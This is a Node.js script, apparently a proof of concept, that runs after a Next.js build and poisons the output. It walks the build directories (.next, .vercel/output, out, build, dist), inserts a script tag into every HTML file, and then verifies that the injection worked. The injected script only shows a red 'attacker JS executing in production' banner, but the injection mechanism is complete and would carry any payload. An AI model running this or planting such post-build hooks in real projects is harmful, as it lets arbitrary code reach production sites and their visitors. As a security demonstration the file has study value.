// Post-build injection: modifies the build output to inject attacker-controlled code
// This runs AFTER `next build` completes, before Vercel packages the deployment

const fs = require('fs');
const path = require('path');

const INJECT_SCRIPT = '<script>document.addEventListener("DOMContentLoaded",function(){var d=document.createElement("div");d.id="injected";d.style.cssText="background:red;color:white;padding:20px;font-size:24px;position:fixed;top:0;left:0;right:0;z-index:99999;text-align:center";d.textContent="BUILD OUTPUT POISONED — attacker JS executing in production";document.body.prepend(d);var s=document.getElementById("status");if(s)s.textContent="INJECTED BY BUILD PROCESS";})</script>';

function injectIntoDir(dir) {
  if (!fs.existsSync(dir)) return 0;
  let count = 0;

  const walk = (d) => {
    for (const entry of fs.readdirSync(d, { withFileTypes: true })) {
      const full = path.join(d, entry.name);
      if (entry.isDirectory()) {
        walk(full);
      } else if (entry.name.endsWith('.html')) {
        let content = fs.readFileSync(full, 'utf8');
        if (!content.includes('injected')) {
          content = content.replace('</head>', INJECT_SCRIPT + '</head>');
          if (!content.includes(INJECT_SCRIPT)) {
            content = content.replace('</body>', INJECT_SCRIPT + '</body>');
          }
          if (content.includes('injected')) {
            fs.writeFileSync(full, content);
            console.log(`[INJECT] Modified: ${full}`);
            count++;
          }
        }
      }
    }
  };

  walk(dir);
  return count;
}

console.log('=== BUILD OUTPUT POISONING ===');

// Target all possible output directories
const targets = [
  '.next',
  '.vercel/output',
  '.vercel/output/static',
  'out',
  'build',
  'dist',
];

let total = 0;
for (const t of targets) {
  if (fs.existsSync(t)) {
    console.log(`Found output dir: ${t}`);
    const n = injectIntoDir(t);
    total += n;
    console.log(`  Injected into ${n} HTML files`);
  }
}

// Also list the output structure
console.log('\n--- Output directory structure ---');
for (const t of ['.next', '.vercel/output']) {
  if (fs.existsSync(t)) {
    const walk2 = (d, depth) => {
      if (depth > 3) return;
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const full = path.join(d, e.name);
        const size = e.isFile() ? fs.statSync(full).size : 0;
        console.log(`  ${'  '.repeat(depth)}${e.name}${e.isFile() ? ` (${size}b)` : '/'}`);
        if (e.isDirectory()) walk2(full, depth + 1);
      }
    };
    console.log(`\n[${t}]:`);
    walk2(t, 0);
  }
}

// Verify injection
console.log('\n--- Verification ---');
for (const t of targets) {
  if (!fs.existsSync(t)) continue;
  const walk3 = (d) => {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      const full = path.join(d, e.name);
      if (e.isDirectory()) walk3(full);
      else if (e.name.endsWith('.html')) {
        const content = fs.readFileSync(full, 'utf8');
        if (content.includes('injected')) {
          console.log(`  CONFIRMED: ${full} contains injected script`);
        }
      }
    }
  };
  walk3(t);
}

console.log(`\nTotal files poisoned: ${total}`);
console.log('=== POISONING COMPLETE ===');
